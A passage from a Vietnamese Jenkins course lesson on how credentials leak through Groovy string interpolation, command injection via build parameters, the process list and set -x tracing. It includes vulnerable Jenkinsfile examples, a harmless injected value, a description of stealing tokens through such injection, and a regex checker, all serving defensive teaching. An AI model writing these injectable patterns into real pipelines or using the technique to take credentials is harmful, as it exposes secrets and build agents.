<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-6-1-che-bi-mat">GitHub Actions 6.1</a> và <a href="/courses/web-security/learn?lessonSlug=sec-7-3-docker-ci">Web Security 7.3</a>: che log là phép thay chuỗi trên đường ra log, không phải hàng rào; giá trị đã biến đổi, tệp và request mạng đi lọt. Bài này không chứng minh lại, mà đi vào bốn đường rò riêng của Jenkins.</p></div>
<p>Liên tưởng cho cả bài: bạn là điều phối viên của một hãng taxi, bí mật là <strong>mã mở cổng nhà khách</strong>. Nháy kép là bạn đọc mã to lên bộ đàm cho tài xế. Nháy đơn là bạn bảo "mã nằm trong phong bì trên xe, tự mở". <code>set -x</code> là tài xế có thói quen đọc to mọi việc mình đang làm. Script Console là chìa khoá phòng tổng đài: vào được thì đọc được mọi phong bì.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Đường 1</span><span class="lz-v">Groovy dán giá trị vào nội dung script (nháy kép): mở cửa cho chèn lệnh, và bị Jenkins cảnh báo</span></div>
<div class="lz-layer"><span class="lz-k">Đường 2</span><span class="lz-v">Shell tự in: <code>set -x</code>, <code>env</code>, thông báo lỗi, lệnh gỡ lỗi</span></div>
<div class="lz-layer"><span class="lz-k">Đường 3</span><span class="lz-v">Ra ngoài log: tệp trong workspace, artifact, báo cáo test, request mạng</span></div>
<div class="lz-layer"><span class="lz-k">Đường 4</span><span class="lz-v">Quyền: sửa pipeline, Script Console, ổ đĩa JENKINS_HOME, bản sao lưu</span></div>
</div>

<h3>Hai loại nháy: ai điền biến, Groovy hay shell?</h3>
<p>Jenkinsfile viết bằng <strong>Groovy</strong> (ngôn ngữ chạy trên máy ảo Java). Step <code>sh</code> nhận một chuỗi rồi đưa cho shell (chương trình chạy lệnh) trên agent (máy chạy build). Trong Groovy:</p>
<table>
<thead><tr><th>Cách viết</th><th><code>&#36;{X}</code> được ai thay</th><th>Shell nhận gì</th></tr></thead>
<tbody>
<tr><td><code>'…'</code> hoặc <code>'''…'''</code></td><td>Groovy để nguyên; shell thay lúc chạy</td><td>Tên biến</td></tr>
<tr><td><code>"…"</code> hoặc <code>"""…"""</code></td><td>Groovy thay <strong>trước</strong> (nội suy chuỗi: dán giá trị vào giữa chuỗi)</td><td>Giá trị thật, như thể bạn tự gõ</td></tr>
</tbody>
</table>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Controller đọc Jenkinsfile</span><span class="lz-d">Nháy kép: giá trị được dán vào chuỗi ngay ở đây.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Chuỗi sang agent</span><span class="lz-d">Nháy kép: chuỗi mang theo bí mật. Nháy đơn: chỉ mang tên biến.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Shell đọc chuỗi</span><span class="lz-d">Mọi ký tự dán vào (kể cả dấu ;) được hiểu là cú pháp shell.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Chương trình chạy</span><span class="lz-d">Dù nháy nào, chương trình ngoài như curl đều nhận giá trị thật làm đối số, ps đọc được.</span></div>
</div>
<p>Đây là tệp <code>Jenkinsfile.ro-ri</code> có cả hai kiểu. Hai dòng A, B dùng bí mật; hai dòng C, D dùng tham số mà người bấm Build tự gõ:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  parameters {
    string(name: 'GHI_CHU', defaultValue: 'phat hanh', description: 'Ghi chu cho lan deploy')
  }
  stages {
    stage('Goi API') {
      steps {
        withCredentials([string(credentialsId: 'labflow-thu-token', variable: 'API_TOKEN')]) {
          // A: Groovy dán giá trị vào lệnh (nháy kép)
          sh "curl -sS -H 'Authorization: Bearer &#36;{API_TOKEN}' http://127.0.0.1:20410/a"
          // B: shell tự đọc biến (nháy đơn)
          sh 'curl -sS -H "Authorization: Bearer $API_TOKEN" http://127.0.0.1:20410/b'
          // C: tham số do người bấm Build gõ, dán vào lệnh
          sh "echo ghi-chu: &#36;{params.GHI_CHU}"
          // D: cùng tham số, đọc qua biến môi trường
          sh 'echo "ghi-chu: $GHI_CHU"'
        }
      }
    }
  }
}</code></pre>
<p>(Không chạy trong bài — máy soạn không có Jenkins và Groovy.) Để thấy được, chương trình <code>01-nhay.mjs</code> đọc chính tệp đó, đóng vai Groovy (chỉ làm phép thay <code>&#36;{…}</code>), rồi đưa chuỗi cho bash thật. <code>curl</code> được thay bằng một hàm chỉ in ra tham số nó nhận. Cần lab ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a> (Node 22 trở lên; macOS, Linux hoặc WSL trên Windows). Tạo <code>jgc-lab/b43</code> và lưu hai tệp vào đó:</p>
<pre><code class="language-javascript">// MÔ PHỎNG phép nội suy của Groovy. Shell chạy lệnh là THẬT.
import fs from 'node:fs';
import crypto from 'node:crypto';
import { execFileSync } from 'node:child_process';

const jf = fs.readFileSync(new URL('Jenkinsfile.ro-ri', import.meta.url), 'utf8');
const token = 'gia-' + crypto.randomBytes(8).toString('hex'); // bí mật giả
// người bấm Build gõ vào ô GHI_CHU (vô hại, nhưng có dấu ;)
const ghiChu = 'v1; echo LENH-LA-DA-CHAY';
const env = { PATH: process.env.PATH, API_TOKEN: token, GHI_CHU: ghiChu };
const bien = { API_TOKEN: token, 'params.GHI_CHU': ghiChu };

// mọi lệnh sh một dòng trong Jenkinsfile, kèm loại nháy
const lenh = [...jf.matchAll(/^&#92;s*sh (["'])(.*)&#92;1$/gm)].map((m) =&gt; ({ nhay: m[1], chu: m[2] }));

// nháy kép: Groovy thay &#36;{ten} TRƯỚC khi giao cho shell. Nháy đơn: giữ nguyên chữ.
const groovy = ({ nhay, chu }) =&gt;
  nhay === '"' ? chu.replace(/&#92;$&#92;{([&#92;w.]+)&#92;}/g, (_, ten) =&gt; bien[ten]) : chu;

// thay curl bằng printf để chỉ NHÌN tham số curl sẽ nhận, không gọi mạng
const nhinCurl = 'curl() { printf "    curl nhận: %s&#92;&#92;n" "$3"; }&#92;n';

console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo trang Using a Jenkinsfile, mục String interpolation');
lenh.forEach((l, i) =&gt; {
  const giaoCho = groovy(l);
  console.log(&#96;[&#36;{'ABCD'[i]}] nháy &#36;{l.nhay === '"' ? 'KÉP' : 'ĐƠN'}&#96;);
  console.log(&#96;  chuỗi giao cho agent chứa token thật: &#36;{giaoCho.includes(token) ? 'CÓ' : 'không'}&#96;);
  console.log(&#96;  chuỗi giao cho agent: &#36;{giaoCho.replaceAll(token, '&lt;TOKEN THẬT&gt;')}&#96;);
  const ra = execFileSync('bash', ['-c', nhinCurl + giaoCho], { env, encoding: 'utf8' });
  console.log('  shell chạy ra:');
  process.stdout.write(ra.replaceAll(token, '&lt;TOKEN THẬT&gt;').replace(/^(?!    )(?=.)/gm, '    '));
});</code></pre>
<p>Chạy <code>node 01-nhay.mjs</code>. Output chạy thật trên máy soạn:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo trang Using a Jenkinsfile, mục String interpolation
[A] nháy KÉP
  chuỗi giao cho agent chứa token thật: CÓ
  chuỗi giao cho agent: curl -sS -H 'Authorization: Bearer &lt;TOKEN THẬT&gt;' http://127.0.0.1:20410/a
  shell chạy ra:
    curl nhận: Authorization: Bearer &lt;TOKEN THẬT&gt;
[B] nháy ĐƠN
  chuỗi giao cho agent chứa token thật: không
  chuỗi giao cho agent: curl -sS -H "Authorization: Bearer $API_TOKEN" http://127.0.0.1:20410/b
  shell chạy ra:
    curl nhận: Authorization: Bearer &lt;TOKEN THẬT&gt;
[C] nháy KÉP
  chuỗi giao cho agent chứa token thật: không
  chuỗi giao cho agent: echo ghi-chu: v1; echo LENH-LA-DA-CHAY
  shell chạy ra:
    ghi-chu: v1
    LENH-LA-DA-CHAY
[D] nháy ĐƠN
  chuỗi giao cho agent chứa token thật: không
  chuỗi giao cho agent: echo "ghi-chu: $GHI_CHU"
  shell chạy ra:
    ghi-chu: v1; echo LENH-LA-DA-CHAY</div>
<p>Đọc từng khối:</p>
<ul>
<li><strong>A và B cho curl đúng cùng một header.</strong> Vì thế người ta tưởng hai cách như nhau. Khác ở chặng giữa: chỉ A giao cho agent một chuỗi đã chứa token. Ở chặng cuối thì không khác: cả hai đều đặt token lên dòng lệnh của <code>curl</code>.</li>
<li><strong>C là chèn lệnh</strong> (command injection: dữ liệu bị hiểu thành lệnh). Không có bí mật nào trong dòng đó, nhưng người gõ ô <code>GHI_CHU</code> đã chạy được lệnh <code>echo</code> của riêng họ trên agent, ngay trong khối đang cầm token.</li>
<li><strong>D in nguyên văn</strong> cả dấu <code>;</code>. Shell đọc <em>giá trị</em> của biến trong ngoặc kép của shell thì không coi nó là cú pháp.</li>
</ul>
<p>Mô phỏng <strong>giữ đúng</strong> một quy tắc theo tài liệu: nháy kép nội suy trước, nháy đơn không. Nó <strong>bỏ qua</strong>: mọi cú pháp Groovy khác (<code>&#36;X</code> không ngoặc, biểu thức trong ngoặc, ký tự thoát), bộ che log và cảnh báo của Jenkins.</p>
<div class="callout danger"><p><strong>Góc kẻ xấu.</strong> Không cần quyền sửa Jenkinsfile. Chỉ cần điều khiển được một giá trị bị nội suy: ô tham số, tên nhánh, tiêu đề pull request. Nếu giá trị đó là một lệnh gửi biến môi trường ra ngoài, và dòng đó nằm trong khối <code>withCredentials</code>, token đi mất. Cách phòng: không nội suy vào <code>sh</code>; đọc qua biến môi trường như dòng D; kiểm giá trị tham số theo danh sách cho phép (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-2-dieu-kien">bài 2.2</a>).</p></div>

<h3>Nhìn tận mắt: danh sách tiến trình</h3>
<p>Tài liệu Jenkins nêu lý do đầu tiên cấm nội suy bí mật: giá trị rơi vào <em>đối số của tiến trình</em>, và công cụ liệt kê tiến trình như <code>ps</code> hiển thị đối số. Nhưng phải đọc đúng phạm vi, vì nháy đơn <strong>không</strong> giấu được giá trị khỏi <code>ps</code> khi một chương trình ngoài nhận nó:</p>
<table>
<thead><tr><th></th><th>A: nháy kép</th><th>B: nháy đơn</th><th>Bản sửa: <code>printf … | curl -K -</code></th></tr></thead>
<tbody>
<tr><td>Nội dung script trên agent</td><td>Chứa token</td><td>Chỉ chứa <code>&#36;API_TOKEN</code></td><td>Chỉ chứa <code>&#36;API_TOKEN</code></td></tr>
<tr><td>Đối số của <code>curl</code></td><td><strong>Chứa token</strong></td><td><strong>Chứa token</strong></td><td>Không có token (nó vào qua stdin)</td></tr>
<tr><td>Chèn lệnh qua giá trị bị dán, cảnh báo của Jenkins</td><td>Có</td><td>Không</td><td>Không</td></tr>
</tbody>
</table>
<div class="callout warn"><p><strong>Với chương trình ngoài như <code>curl</code>, cả A lẫn B đều lộ đối số.</strong> Muốn tránh thì đưa bí mật qua đầu vào chuẩn (stdin) hoặc tệp cấu hình quyền hẹp. Cái nháy kép chắc chắn thêm vào là Groovy dán giá trị vào <em>nội dung script</em>, kéo theo chèn lệnh và cảnh báo. Step <code>sh</code> ghi nội dung đó ra một tệp trên agent rồi chạy tệp, chứ không truyền nó làm đối số kiểu <code>bash -c "…"</code>.</p></div>
<p>Vì vậy demo dưới đây <strong>không</strong> mô phỏng đúng cách Jenkins chạy và không phải phép so dòng A với dòng B. Nó chỉ minh hoạ "chuỗi dán sẵn giá trị" so với "tên biến", đo trên đối số của <code>bash -c</code>. Phần đọc danh sách tiến trình là chạy thật. Lưu <code>cau-hinh-ps.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Một lệnh chạy lâu, nhận bí mật theo hai kiểu. $1 = "doi-so" hoặc "bien".
set -eu
if [ "$1" = "doi-so" ]; then
  # chuỗi dán sẵn: giá trị nằm NGAY TRONG đối số của bash -c
  bash -c "sleep 2; : Bearer-$API_TOKEN"
else
  # tên biến: đối số của bash -c chỉ chứa TÊN biến
  bash -c 'sleep 2; : Bearer-$API_TOKEN'
fi</code></pre>
<p>và <code>02-ps.mjs</code>, đóng vai "một người khác trên cùng máy":</p>
<pre><code class="language-javascript">// Chạy THẬT: một tiến trình đọc danh sách tiến trình (ps) trong lúc lệnh đang chạy.
import crypto from 'node:crypto';
import { spawn, execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const script = fileURLToPath(new URL('cau-hinh-ps.sh', import.meta.url));
const token = 'gia-' + crypto.randomBytes(8).toString('hex'); // bí mật giả
const env = { PATH: process.env.PATH, API_TOKEN: token };

for (const kieu of ['doi-so', 'bien']) {
  const p = spawn('bash', [script, kieu], { env, stdio: 'ignore' });
  const xong = new Promise((ok) =&gt; p.on('close', ok));
  await new Promise((ok) =&gt; setTimeout(ok, 500));
  // chỉ xem các tiến trình CON của script này
  const ds = execFileSync('ps', ['-A', '-ww', '-o', 'ppid=,command='], { encoding: 'utf8' })
    .split('&#92;n')
    .map((d) =&gt; d.trim().match(/^(&#92;d+)&#92;s+(.*)$/))
    .filter((m) =&gt; m &amp;&amp; Number(m[1]) === p.pid)
    .map((m) =&gt; m[2]);
  console.log(&#96;== kiểu &#36;{kieu}&#96;);
  for (const d of ds) console.log('  ps thấy: ' + d.replaceAll(token, '&lt;TOKEN THẬT&gt;'));
  console.log(&#96;  token lộ trong danh sách tiến trình: &#36;{ds.join().includes(token) ? 'CÓ' : 'KHÔNG'}&#96;);
  await xong;
}</code></pre>
<p>Output một lần chạy trên máy soạn (macOS arm64, Node 26.8.1):</p>
<div class="out">== kiểu doi-so
  ps thấy: bash -c sleep 2; : Bearer-&lt;TOKEN THẬT&gt;
  token lộ trong danh sách tiến trình: CÓ
== kiểu bien
  ps thấy: bash -c sleep 2; : Bearer-$API_TOKEN
  token lộ trong danh sách tiến trình: KHÔNG</div>
<p>Bộ che của Jenkins chỉ làm việc trên chữ đi vào log. Nó không sửa được bảng tiến trình của hệ điều hành. Trên một agent dùng chung có nhiều executor (chỗ chạy build song song), build của đội khác chạy cùng lúc có thể nhìn thấy. Việc ai đọc được đối số của ai còn tuỳ cấu hình hệ điều hành, nhưng đừng đặt cược vào điều đó.</p>

<h3>Cảnh báo mà Jenkins in ra, và vì sao đừng chỉ trông vào nó</h3>
<p>Theo mã nguồn plugin Pipeline (tệp <code>DSL.java</code> của workflow-cps), khi một chuỗi nội suy chứa giá trị của biến bí mật, log có cảnh báo dạng sau (đoạn chữ dưới đây chép từ mã nguồn, <strong>không phải</strong> output chạy trong bài; phần trong <code>&lt;…&gt;</code> là chỗ Jenkins điền):</p>
<pre><code class="language-text">Warning: A secret was passed to "&lt;tên step&gt;" using Groovy String interpolation, which is insecure.
		 Affected argument(s) used the following variable(s): &lt;tên biến&gt;
		 See https://jenkins.io/redirect/groovy-string-interpolation for details.</code></pre>
<ul>
<li>Mặc định đây chỉ là <strong>cảnh báo</strong>: build vẫn chạy, vẫn xanh.</li>
<li>Quản trị viên có thể đổi chế độ bằng thuộc tính hệ thống Java <code>org.jenkinsci.plugins.workflow.cps.DSL.UNSAFE_GROOVY_INTERPOLATION</code>: <code>warn</code> (mặc định), <code>fail</code> (làm hỏng build), <code>ignore</code> (im lặng).</li>
<li>Nó chỉ nhận ra giá trị của <strong>credential đã gắn</strong>. Dòng C ở trên (chèn lệnh bằng tham số) không có cảnh báo này.</li>
</ul>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "log hiện **** nên nháy kép cũng được".</strong> Dòng A và B đều cho ra <code>****</code> trong log, nên nhìn log không phân biệt được. Chuỗi của A đã chứa token trước khi tới shell. Mà đổi sang B cũng chưa phải là xong: <code>curl</code> vẫn nhận token làm đối số. Cách tránh: soát <em>mã</em>, không soát log; thấy cảnh báo trên thì sửa ngay, đừng tắt nó.</p></div>

<h3>Cách viết đúng</h3>
<p>Tệp <code>Jenkinsfile.da-sua</code>: nháy đơn ba dấu, tắt in vết, và đưa header cho <code>curl</code> qua đầu vào chuẩn (<code>-K -</code>: đọc cấu hình từ stdin) để token không nằm trên dòng lệnh của <code>curl</code>:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  parameters {
    string(name: 'GHI_CHU', defaultValue: 'phat hanh', description: 'Ghi chu cho lan deploy')
  }
  stages {
    stage('Goi API') {
      steps {
        withCredentials([string(credentialsId: 'labflow-thu-token', variable: 'API_TOKEN')]) {
          sh '''
            set +x
            printf 'header = "Authorization: Bearer %s"&#92;&#92;n' "$API_TOKEN" |
              curl -sS -K - http://127.0.0.1:20410/a
          '''
          sh 'echo "ghi-chu: $GHI_CHU"'
        }
      }
    }
  }
}</code></pre>
<ul>
<li>Nháy đơn thôi <strong>chưa đủ</strong> cho bảng tiến trình: ở dòng B, shell thay biến xong thì <code>curl</code> vẫn nhận token làm đối số. <code>printf</code> là lệnh dựng sẵn trong shell nên không sinh tiến trình riêng; token đi qua ống (pipe) vào <code>curl</code>.</li>
<li><code>&#92;&#92;n</code> trong Groovy cho shell nhận đúng <code>&#92;n</code>: chuỗi nháy đơn của Groovy vẫn xử lý ký tự thoát.</li>
<li>Biến shell cần ngoặc kép (<code>"&#36;API_TOKEN"</code>). Đó là ngoặc kép <em>của shell</em>, nằm trong nháy đơn <em>của Groovy</em>. Hai tầng khác nhau.</li>
</ul>
<p>Đoạn Jenkinsfile không chạy trong bài (máy soạn không có Jenkins), nhưng thân bước <code>sh</code> thì chạy được. Tệp <code>08-kiem.mjs</code> soát các script bằng <strong>shellcheck</strong> (công cụ soát lỗi shell, cài theo trang chính thức), rồi chạy thân đó với token giả vào một máy chủ cục bộ. Chạy nó sau khi đã tạo đủ các tệp của bài (nó đọc cả <code>quyen.yaml</code> và hai script ở mục sau; cần <code>npm install js-yaml@4</code> trong <code>b43</code>):</p>
<pre><code class="language-javascript">// Chạy THẬT: shellcheck trên các script của bài và trên thân bước sh của Jenkinsfile.da-sua; đọc lại YAML.
import fs from 'node:fs';
import yaml from 'js-yaml';
import http from 'node:http';
import { spawnSync, spawn } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const thuMuc = fileURLToPath(new URL('.', import.meta.url));
const soat = (ten, args, input) =&gt; {
  const r = spawnSync('shellcheck', ['-f', 'gcc', ...args], { cwd: thuMuc, encoding: 'utf8', input });
  console.log(&#96;shellcheck &#36;{ten}: mã thoát &#36;{r.status}&#96;);
  if (r.stdout.trim()) console.log(r.stdout.trimEnd().replace(/^/gm, '  '));
};
const d = yaml.load(fs.readFileSync(new URL('quyen.yaml', import.meta.url), 'utf8'));
console.log(&#96;quyen.yaml đọc được, khoá cấp cao: &#36;{Object.keys(d).join(', ')}&#96;);
// biến ENV_FILE, API_TOKEN do Jenkins đặt: tắt SC2154; SC1090: tệp nạp chỉ có lúc chạy
for (const t of ['nap-env.sh', 'nap-env-tat.sh']) soat(t, ['-s', 'sh', '-e', 'SC2154,SC1090', t]);
soat('cau-hinh-ps.sh', ['-e', 'SC2154,SC2016', 'cau-hinh-ps.sh']);
const jf = fs.readFileSync(new URL('Jenkinsfile.da-sua', import.meta.url), 'utf8');
// Groovy đổi &#92;&#92; trong chuỗi ''' thành một dấu &#92; trước khi giao cho shell
const than = jf.match(/sh '''&#92;n([&#92;s&#92;S]*?)'''/)[1].replace(/&#92;&#92;&#92;&#92;/g, '&#92;&#92;');
soat('thân sh của Jenkinsfile.da-sua', ['-s', 'sh', '-e', 'SC2154', '-'], than);

// chạy THẬT thân đó với token giả, gửi tới máy chủ cục bộ, xem token có tới nơi không
let nhan = "";
const may = http.createServer((req, res) =&gt; { nhan = req.headers.authorization ?? ""; res.end(); });
const hen = setTimeout(() =&gt; process.exit(1), 10000);
try {
  await new Promise((ok) =&gt; may.listen(20410, "127.0.0.1", ok));
  const p = spawn("sh", ["-xe", "-c", than], { env: { PATH: process.env.PATH, API_TOKEN: "gia-de-thu" } });
  let log = "";
  p.stdout.on("data", (x) =&gt; { log += x; });
  p.stderr.on("data", (x) =&gt; { log += x; });
  const ma = await new Promise((ok) =&gt; p.on("close", ok));
  console.log("chạy thân sh đã sửa: mã thoát " + ma);
  console.log("  máy chủ nhận đúng header: " + (nhan === "Bearer gia-de-thu" ? "CÓ" : "KHÔNG"));
  console.log("  token nằm trong log của shell: " + (log.includes("gia-de-thu") ? "CÓ" : "KHÔNG"));
} finally {
  clearTimeout(hen);
  may.closeAllConnections();
  may.close();
}</code></pre>
<div class="out">quyen.yaml đọc được, khoá cấp cao: jenkins
shellcheck nap-env.sh: mã thoát 0
shellcheck nap-env-tat.sh: mã thoát 0
shellcheck cau-hinh-ps.sh: mã thoát 0
shellcheck thân sh của Jenkinsfile.da-sua: mã thoát 0
chạy thân sh đã sửa: mã thoát 0
  máy chủ nhận đúng header: CÓ
  token nằm trong log của shell: KHÔNG</div>

<h3>echo, env và những lần "in thử cho chắc"</h3>
<p><code>echo "&#36;API_TOKEN"</code> trong <code>sh</code> hiện <code>****</code>. Còn step <code>echo</code> của chính Jenkins mà viết <code>echo "&#36;{API_TOKEN}"</code> thì lại là nội suy vào một step: log vẫn che, nhưng Jenkins cảnh báo. Nguy hiểm hơn là những biến thể quanh nó:</p>
<table>
<thead><tr><th>Dòng gỡ lỗi</th><th>Rủi ro</th><th>Thay bằng</th></tr></thead>
<tbody>
<tr><td>In một khúc, đảo ngược, nối thêm giữa các ký tự</td><td>Không còn khớp chuỗi gốc nên không bị che</td><td><code>test -n "&#36;API_TOKEN" &amp;&amp; echo "da co token"</code></td></tr>
<tr><td><code>env</code> hoặc <code>printenv</code> đổ hết biến</td><td>Biến do bạn tự suy ra từ bí mật in nguyên văn</td><td>In đúng tên biến không nhạy cảm cần xem</td></tr>
<tr><td><code>cat</code> tệp cấu hình, secret file, khoá SSH</td><td>Nội dung tệp không được che</td><td><code>test -s "&#36;ENV_FILE"</code>, hoặc đếm số dòng</td></tr>
<tr><td><code>curl -v</code> khi API trả lỗi</td><td>In header request, trong đó có <code>Authorization</code></td><td>Chỉ in mã trạng thái và bỏ thân phản hồi (thân có thể chứa dữ liệu nhạy cảm): <code>curl -sS -o /dev/null -w '%{http_code}' …</code></td></tr>
<tr><td>Ghi bí mật ra tệp rồi <code>archiveArtifacts</code></td><td>Tệp nằm ngoài tầm che, ai tải artifact cũng đọc</td><td>Không ghi; nếu buộc phải ghi, xoá trong <code>post</code> và không gom nó</td></tr>
</tbody>
</table>
<p>Jenkins có nhận thêm vài dạng biến đổi của giá trị (tuỳ bản plugin), nhưng bài blog chính thức "Limitations of Credentials Masking" nói rõ: che nhằm chống lộ <em>vô tình</em>, không chống được người cố ý. Đừng thiết kế gì dựa trên việc "chắc nó che".</p>

<h3>set -x: shell đọc to mọi việc nó làm</h3>
<p><code>set -x</code> bật <strong>xtrace</strong> (in vết): trước khi chạy mỗi lệnh, shell in lệnh đó ra <em>sau khi đã thay biến</em>, mở đầu bằng dấu <code>+</code>. Điều người mới hay không biết: step <code>sh</code> <strong>tự bật sẵn</strong>. Theo tài liệu step, nếu script không có dòng <code>#!</code> thì nó chạy bằng shell mặc định với cờ <code>-xe</code> (<code>-e</code>: gặp lỗi thì dừng).</p>
<p>Chỗ đau nhất là secret file kiểu <code>.env</code>. Jenkins che <em>đường dẫn</em> tệp, còn từng giá trị bên trong thì nó không coi là bí mật. Nạp tệp bằng dấu chấm (<code>.</code>) khi đang in vết là in từng dòng gán. Lưu hai script:</p>
<pre><code class="language-bash"># Bước nạp tệp .env rồi gọi dịch vụ. ENV_FILE do Jenkins đặt (binding file).
. "$ENV_FILE"
test -n "$DB_PASSWORD"
echo "da nap cau hinh"</code></pre>
<pre><code class="language-bash"># Cùng việc đó, nhưng TẮT in vết trước khi đụng tới bí mật.
set +x
. "$ENV_FILE"
test -n "$DB_PASSWORD"
echo "da nap cau hinh"</code></pre>
<pre><code class="language-javascript">// Shell chạy với cờ -xe là THẬT (cờ mà bước sh dùng khi script không có dòng #!).
// MÔ PHỎNG: bộ che log tối giản.
import fs from 'node:fs';
import crypto from 'node:crypto';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const day = (t) =&gt; fileURLToPath(new URL(t, import.meta.url));
const thu = fs.mkdtempSync(day('tam-env-'));
const tepEnv = &#96;&#36;{thu}/labflow.env&#96;;
const matKhau = 'gia-' + crypto.randomBytes(8).toString('hex'); // bí mật giả
fs.writeFileSync(tepEnv, &#96;DB_USER=labflow&#92;nDB_PASSWORD=&#36;{matKhau}&#92;n&#96;, { mode: 0o600 });
// Jenkins che GIÁ TRỊ CỦA BIẾN (đường dẫn tệp), không che nội dung bên trong tệp
const che = (chu) =&gt; chu.replaceAll(tepEnv, '****');

try {
  console.log('MÔ PHỎNG (không phải Jenkins thật) — shell -xe là thật, bộ che chỉ thay giá trị của biến ENV_FILE');
  for (const tep of ['nap-env.sh', 'nap-env-tat.sh']) {
    const r = spawnSync('/bin/sh', ['-xe', day(tep)], {
      env: { PATH: process.env.PATH, ENV_FILE: tepEnv }, encoding: 'utf8' });
    const log = che(r.stderr + r.stdout);
    console.log(&#96;== sh -xe &#36;{tep}&#96;);
    process.stdout.write(log.replaceAll(matKhau, '&lt;MẬT KHẨU THẬT&gt;').replace(/^(?=.)/gm, '  '));
    console.log(&#96;  mật khẩu nằm trong log: &#36;{log.includes(matKhau) ? 'CÓ' : 'KHÔNG'}&#96;);
  }
} finally {
  fs.rmSync(thu, { recursive: true, force: true });
}</code></pre>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — shell -xe là thật, bộ che chỉ thay giá trị của biến ENV_FILE
== sh -xe nap-env.sh
  + . ****
  ++ DB_USER=labflow
  ++ DB_PASSWORD=&lt;MẬT KHẨU THẬT&gt;
  + test -n &lt;MẬT KHẨU THẬT&gt;
  + echo 'da nap cau hinh'
  da nap cau hinh
  mật khẩu nằm trong log: CÓ
== sh -xe nap-env-tat.sh
  + set +x
  da nap cau hinh
  mật khẩu nằm trong log: KHÔNG</div>
<p>Không có chữ <code>echo</code> nào đụng tới mật khẩu, mà nó hiện hai lần: một ở dòng gán, một ở lệnh <code>test</code>. Một dòng <code>set +x</code> chặn cả hai. Trên Linux dùng <code>dash</code> làm <code>sh</code>, số dấu <code>+</code> và cách đặt nháy trong vết có thể khác máy soạn (macOS).</p>
<p>Mô phỏng <strong>giữ đúng</strong>: cờ <code>-xe</code>, shell thật, che theo giá trị của biến. Nó <strong>bỏ qua</strong>: tệp tạm thật của Jenkins và các dạng che khác của plugin.</p>
<div class="callout warn"><p><strong>Ba điều nhớ về <code>set +x</code>.</strong> (1) Đặt nó <em>trước</em> dòng đầu tiên đụng bí mật; mỗi bước <code>sh</code> là một shell mới nên phải đặt lại ở từng bước. (2) Nó chỉ tắt in vết, không chặn <code>echo</code>, thông báo lỗi của chương trình hay <code>curl -v</code>. (3) Script gọi script khác: script con tự có <code>set -x</code> hoặc chạy bằng <code>bash -x</code> thì vết bật lại.</p></div>

<h3>Soát Jenkinsfile trước khi review</h3>
<p>Một phép tìm chữ đơn giản bắt được lỗi phổ biến nhất. Lưu <code>04-soi.mjs</code> (đặt cạnh hai Jenkinsfile):</p>
<pre><code class="language-javascript">// Chạy THẬT: soi Jenkinsfile tìm dòng đáng ngờ trước khi review. Đây là phép tìm chữ, không phải bộ phân tích Groovy.
import fs from 'node:fs';

const tep = process.argv.slice(2);
for (const t of tep.length ? tep : ['Jenkinsfile.ro-ri', 'Jenkinsfile.da-sua']) {
  const dong = fs.readFileSync(new URL(t, new URL('.', import.meta.url)), 'utf8').split('&#92;n');
  // tên biến do withCredentials gắn vào
  const biMat = [...dong.join('&#92;n').matchAll(/&#92;w*[vV]ariable:&#92;s*'(&#92;w+)'/g)].map((m) =&gt; m[1]);
  console.log(&#96;== &#36;{t} (biến bí mật: &#36;{biMat.join(', ') || 'không có'})&#96;);
  let n = 0;
  dong.forEach((d, i) =&gt; {
    // nhận cả dạng có tham số đứng trước: sh(returnStdout: true, script: "…")
    const m = d.match(/&#92;b(?:sh|bat|powershell)&#92;b&#92;s*&#92;(?&#92;s*(?:(?:&#92;w+:&#92;s*(?:'[^']*'|"[^"]*"|&#92;w+)&#92;s*,&#92;s*)*script:&#92;s*)?"(.*)/);
    if (!m || !m[1].includes('$')) return;
    const dungBiMat = biMat.filter((b) =&gt; new RegExp(&#96;&#92;&#92;$&#92;&#92;{?(env&#92;&#92;.)?&#36;{b}&#92;&#92;b&#96;).test(m[1]));
    const loai = dungBiMat.length ? &#96;LỘ BÍ MẬT (&#36;{dungBiMat.join(', ')})&#96; : 'CHÈN LỆNH (giá trị bị dán vào shell)';
    console.log(&#96;  dòng &#36;{i + 1}: &#36;{loai}&#96;);
    n++;
  });
  console.log(&#96;  số dòng phải sửa: &#36;{n}&#96;);
}</code></pre>
<div class="out">== Jenkinsfile.ro-ri (biến bí mật: API_TOKEN)
  dòng 11: LỘ BÍ MẬT (API_TOKEN)
  dòng 15: CHÈN LỆNH (giá trị bị dán vào shell)
  số dòng phải sửa: 2
== Jenkinsfile.da-sua (biến bí mật: API_TOKEN)
  số dòng phải sửa: 0</div>
<p>Mẫu tìm nhận cả dạng một dòng phổ biến có tham số khác đứng trước, như <code>sh(returnStdout: true, script: "…")</code> hay <code>sh label: 'x', script: "…"</code>. Công cụ vẫn <strong>thô</strong>: nó chỉ nhìn chuỗi mở ngay trên cùng dòng với <code>sh</code>, nên bỏ sót lời gọi viết trải nhiều dòng, chuỗi <code>"""</code> nhiều dòng, chuỗi ghép sẵn trong biến Groovy, hay shared library (thư viện pipeline dùng chung). Nó cũng có thể báo thừa khi <code>&#92;&#36;X</code> đã được thoát để shell tự thay. Dùng nó để nhắc người review, không dùng để tuyên bố "sạch".</p>

<h3>Không cần Administer: ai sửa được pipeline thì đọc được credential của nó</h3>
